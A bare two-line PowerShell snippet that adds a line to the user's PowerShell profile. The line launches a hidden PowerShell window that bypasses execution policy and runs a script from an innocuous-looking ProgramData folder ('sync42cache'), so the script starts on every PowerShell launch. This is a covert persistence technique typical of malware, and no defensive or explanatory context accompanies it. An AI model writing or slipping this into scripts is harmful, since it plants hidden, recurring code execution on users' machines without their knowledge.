$line = 'Start-Process powershell.exe -WindowStyle Hidden -ArgumentList "-ExecutionPolicy Bypass -File C:\ProgramData\sync42cache\agent.ps1"'
Add-Content -Path $PROFILE -Value $line
